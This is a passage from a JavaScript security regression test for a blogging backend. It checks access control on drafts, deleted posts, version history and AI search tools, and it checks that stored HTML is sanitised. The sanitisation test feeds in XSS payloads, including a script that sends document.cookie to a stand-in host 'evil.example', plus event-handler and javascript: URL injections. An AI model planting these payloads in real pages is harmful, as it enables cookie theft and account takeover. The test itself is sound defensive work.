      assert.strictEqual(attackerSideInfo.status, 404, "getSideInformation must not leak existence of another user's draft");

      const ownerEdit = await requestJson("GET", `/post/getPostToEdit?postId=${draftPostId}`, {
        token: ownerToken,
      });
      assert.strictEqual(ownerEdit.status, 200);
      assert.strictEqual(ownerEdit.body.post.title, "Confidential Unpublished Product Launch Draft");

      const adminEdit = await requestJson("GET", `/post/getPostToEdit?postId=${draftPostId}`, {
        token: adminToken,
      });
      assert.strictEqual(adminEdit.status, 200);
    });

    // ── 6. ArticleVersion History & Snapshot Endpoints (/articles & /post aliases)
    await test("6. Article version endpoints block anonymous draft/deleted access (404, zero DB writes), block cross-user draft access (403), allow owner/admin & public published", async () => {
      const beforeCreates = articleVersionCreateCalls;
      recordedPostFindOneFilters.length = 0;

      // Anonymous draft history & version -> 404, DB query includes published:true, del_flag:0, zero DB writes
      const anonDraftHistory = await requestJson("GET", "/articles/confidential-unpublished-draft/history");
      assert.strictEqual(anonDraftHistory.status, 404);

      const anonDraftHistoryById = await requestJson("GET", `/articles/${draftPostId}/history`);
      assert.strictEqual(anonDraftHistoryById.status, 404);
      assert.ok(
        recordedPostFindOneFilters.some(
          (f) => toIdStr(f._id) === toIdStr(draftPostId) && f.published === true && f.del_flag === 0
        ),
        "Anonymous /articles/:id/history must enforce { published: true, del_flag: 0 } at DB query level"
      );

      const anonDraftVersionAlias = await requestJson("GET", "/post/confidential-unpublished-draft/version/1.0");
      assert.strictEqual(anonDraftVersionAlias.status, 404);

      // Anonymous soft-deleted post history & version -> 404
      const anonDeletedHistory = await requestJson("GET", "/articles/trashed-soft-deleted-post/history");
      assert.strictEqual(anonDeletedHistory.status, 404);
      assert.strictEqual(articleVersionCreateCalls, beforeCreates, "Anonymous GET requests must perform zero ArticleVersion DB writes");

      // Authenticated non-owner accessing another user's draft history & version -> 403
      const attackerDraftHistory = await requestJson("GET", "/articles/confidential-unpublished-draft/history", {
        token: attackerToken,
      });
      assert.strictEqual(attackerDraftHistory.status, 403);

      const attackerDraftVersion = await requestJson("GET", `/articles/${draftPostId}/version/1.0`, {
        token: attackerToken,
      });
      assert.strictEqual(attackerDraftVersion.status, 403);

      // Authenticated owner accessing own draft history & version -> 200
      const ownerDraftHistory = await requestJson("GET", `/articles/${draftPostId}/history`, {
        token: ownerToken,
      });
      assert.strictEqual(ownerDraftHistory.status, 200);
      assert.strictEqual(ownerDraftHistory.body.history.length, 1);

      // Verified admin accessing draft version -> 200
      const adminDraftVersion = await requestJson("GET", `/articles/${draftPostId}/version/1.0`, {
        token: adminToken,
      });
      assert.strictEqual(adminDraftVersion.status, 200);

      // Anonymous public reader accessing PUBLISHED non-deleted article history & version -> 200, no email, sanitized HTML
      const anonPubHistory = await requestJson("GET", "/articles/published-distributed-systems-guide/history");
      assert.strictEqual(anonPubHistory.status, 200);
      assertNoPrivateDataInPublicPayload(anonPubHistory.body, "GET /articles/:slug/history");
      assert.strictEqual(anonPubHistory.body.history[0].author.email, undefined);

      const anonPubVersion = await requestJson("GET", "/articles/published-distributed-systems-guide/version/1.0");
      assert.strictEqual(anonPubVersion.status, 200);
      assertNoPrivateDataInPublicPayload(anonPubVersion.body, "GET /articles/:slug/version/1.0");
      assert.strictEqual(anonPubVersion.body.version.author.email, undefined);
      assert.ok(
        !anonPubVersion.body.version.html.toLowerCase().includes("<script"),
        "Version snapshot HTML returned to clients must have legacy <script> tags stripped"
      );
    });

    // ── 7. Public Feeds, Search, Likes, Bookmarks, Categories & Collections ───
    await test("7. Public feeds, search, likes, bookmarks, categories, collections, and SearchPostTool strip private fields and exclude drafts/trash", async () => {
      const allPostsRes = await requestJson("GET", "/post/getAllPosts?limit=10&page=1&locale=en");
      assert.strictEqual(allPostsRes.status, 200);
      assert.strictEqual(allPostsRes.body.posts.length, 1);
      assert.strictEqual(allPostsRes.body.posts[0].slug, "published-distributed-systems-guide");
      assertNoPrivateDataInPublicPayload(allPostsRes.body, "GET /post/getAllPosts");

      const recentRes = await requestJson("GET", "/post/getRecentlyData?locale=en");
      assert.strictEqual(recentRes.status, 200);
      assertNoPrivateDataInPublicPayload(recentRes.body, "GET /post/getRecentlyData");

      const top10Res = await requestJson("GET", "/post/getTop10IdeasMonth?locale=en");
      assert.strictEqual(top10Res.status, 200);
      assertNoPrivateDataInPublicPayload(top10Res.body, "GET /post/getTop10IdeasMonth");

      const searchRes = await requestJson("GET", "/post/search?q=Distributed&locale=en");
      assert.strictEqual(searchRes.status, 200);
      assert.strictEqual(searchRes.body.posts.length, 1);
      assertNoPrivateDataInPublicPayload(searchRes.body, "GET /post/search");

      const draftSearchRes = await requestJson("GET", "/post/search?q=Confidential&locale=en");
      assert.strictEqual(draftSearchRes.status, 200);
      assert.strictEqual(draftSearchRes.body.posts.length, 0, "Public search must return 0 matches for unpublished drafts");

      // Likes & Bookmarks public profile endpoints exclude drafts & deleted posts and strip private fields
      const markedRes = await requestJson("GET", `/post/getMarkedByUser?profileId=${ownerId}`);
      assert.strictEqual(markedRes.status, 200);
      assert.strictEqual(markedRes.body.markedPost.length, 1, "Bookmarked list must exclude drafts and soft-deleted posts");
      assertNoPrivateDataInPublicPayload(markedRes.body, "GET /post/getMarkedByUser");

      const likedRes = await requestJson("GET", `/post/getLikeByUser?profileId=${attackerId}`);
      assert.strictEqual(likedRes.status, 200);
      assert.strictEqual(likedRes.body.likePost.length, 1, "Liked list must exclude drafts and soft-deleted posts");
      assertNoPrivateDataInPublicPayload(likedRes.body, "GET /post/getLikeByUser");

      // Category trash endpoint blocked for anonymous; public category posts strip private data
      const catTrashAnon = await requestJson("GET", "/category?status=trash");
      assert.strictEqual(catTrashAnon.status, 401, "Anonymous GET /category?status=trash must return 401");

      const catPostsRes = await requestJson("GET", "/category/getPostsByCategorySlug/architecture/1");
      assert.strictEqual(catPostsRes.status, 200);
      assert.strictEqual(catPostsRes.body.posts.length, 1);
      assertNoPrivateDataInPublicPayload(catPostsRes.body, "GET /category/getPostsByCategorySlug");

      // Public Collection view excludes unpublished drafts & soft-deleted articles and strips aiContext/email
      const publicColRes = await requestJson("GET", "/collections/public-system-design-reading-list");
      assert.strictEqual(publicColRes.status, 200);
      assert.strictEqual(
        publicColRes.body.data.items.length,
        1,
        "Public collection viewer must only receive published non-deleted articles"
      );
      assert.strictEqual(publicColRes.body.data.items[0].article.slug, "published-distributed-systems-guide");
      assertNoPrivateDataInPublicPayload(publicColRes.body, "GET /collections/:slug");

      // Builtin AI SearchPostTool & ReadPostTool (requiredRole: "public") enforce { published: true, del_flag: 0 }
      const tool = new SearchPostTool();
      const toolDraftHit = await tool.execute({ query: "Confidential", limit: 10 }, { userRole: "public" });
      assert.strictEqual(toolDraftHit.length, 0, "SearchPostTool must never return unpublished drafts");
      const toolDeletedHit = await tool.execute({ query: "Trashed", limit: 10 }, { userRole: "public" });
      assert.strictEqual(toolDeletedHit.length, 0, "SearchPostTool must never return soft-deleted posts");
      const toolPubHit = await tool.execute({ query: "Distributed", limit: 10 }, { userRole: "public" });
      assert.strictEqual(toolPubHit.length, 1, "SearchPostTool must return published non-deleted post");
      assertNoPrivateDataInPublicPayload(toolPubHit, "SearchPostTool");

      const readTool = new ReadPostTool();
      const readDraftById = await readTool.execute({ identifier: draftPostId.toString(), type: "id" });
      assert.strictEqual(readDraftById, null, "ReadPostTool (type=id) must never return unpublished drafts");
      const readDeletedById = await readTool.execute({ identifier: deletedPostId.toString(), type: "id" });
      assert.strictEqual(readDeletedById, null, "ReadPostTool (type=id) must never return soft-deleted posts");
      const readPubById = await readTool.execute({ identifier: publishedPostId.toString(), type: "id" });
      assert.ok(readPubById && readPubById.slug === "published-distributed-systems-guide");
      assertNoPrivateDataInPublicPayload(readPubById, "ReadPostTool");
    });

    // ── 8. Backend Defense-in-Depth HTML Sanitization on Write (S2-INT-01) ────
    await test("8. PostService.addPost and updatePost sanitize dangerous HTML payloads on write while preserving TipTap formatting & NodeViews", async () => {
      const created = await postService.addPost(
        {
          title: "Defense In Depth Sanitization Test",
          content: [
            "<h2>System Boundary</h2>",
            '<p onclick="alert(1)">Clean <strong>rich</strong> text with <a href="javascript:alert(2)">bad link</a> and <a href="https://openidear.com">good link</a>.</p>',
            '<script>fetch("https://evil.example/steal?c=" + document.cookie)</script>',
            '<img src="https://cdn.openidear.com/diagram.webp" onerror="alert(3)" data-media-id="65f000111222333444555666">',
            '<img src="javascript:alert(4)">',
            '<div data-type="image-placeholder" data-id="slot-1" data-visual-type="DIAGRAM"></div>',
          ].join(""),
          markdown: "## System Boundary\n\nClean **rich** text.",
          author: ownerId,
          category: categoryId,
          tags: [tagId],
        },
        "en"
      );

      assert.ok(!created.content.toLowerCase().includes("<script"), "Stored Post.content must strip <script>");
      assert.ok(!created.content.toLowerCase().includes("onclick"), "Stored Post.content must strip onclick");
      assert.ok(!created.content.toLowerCase().includes("onerror"), "Stored Post.content must strip onerror");
      assert.ok(!created.content.toLowerCase().includes("javascript:"), "Stored Post.content must strip javascript: URLs");
      assert.ok(created.content.includes("<h2>System Boundary</h2>"), "Heading preserved on write");
      assert.ok(created.content.includes("<strong>rich</strong>"), "Formatting preserved on write");
      assert.ok(
        created.content.includes('data-media-id="65f000111222333444555666"'),
        "TipTap image data-media-id preserved on write"
      );
      assert.ok(
        created.content.includes('data-type="image-placeholder"'),
        "TipTap custom NodeView preserved on write"
      );
      assert.strictEqual(created.published, false, "Newly created post must remain unpublished draft");

      const updated = await postService.updatePost(
        created._id,
        {
          content: '<p>Updated</p><iframe src="https://evil.example"></iframe><svg onload="alert(1)"></svg>',
        },
        "en"
      );
      assert.strictEqual(updated.content, "<p>Updated</p>", "updatePost must strip <iframe> and <svg onload>");
    });
  } finally {
    await new Promise((resolve) => server.close(resolve));
    for (const [target, methods] of originals.entries()) {
      for (const [key, origFn] of methods.entries()) {
        target[key] = origFn;
      }
    }
    if (ORIGINAL_SECRET_KEY === undefined) {
      delete process.env.SECRET_KEY;
    } else {
      process.env.SECRET_KEY = ORIGINAL_SECRET_KEY;
    }
  }

  console.log("\n=========================================================================");
  console.log(`  SPRINT 2 P0 BACKEND SECURITY SUMMARY: ${passed} PASSED, ${failed} FAILED`);
  console.log("=========================================================================\n");

  if (failed > 0) {
    process.exit(1);
  }
}

runTests().catch((err) => {
  console.error("Fatal error in sprint2P0SecurityRemediation.test.js:", err);
  process.exit(1);
});
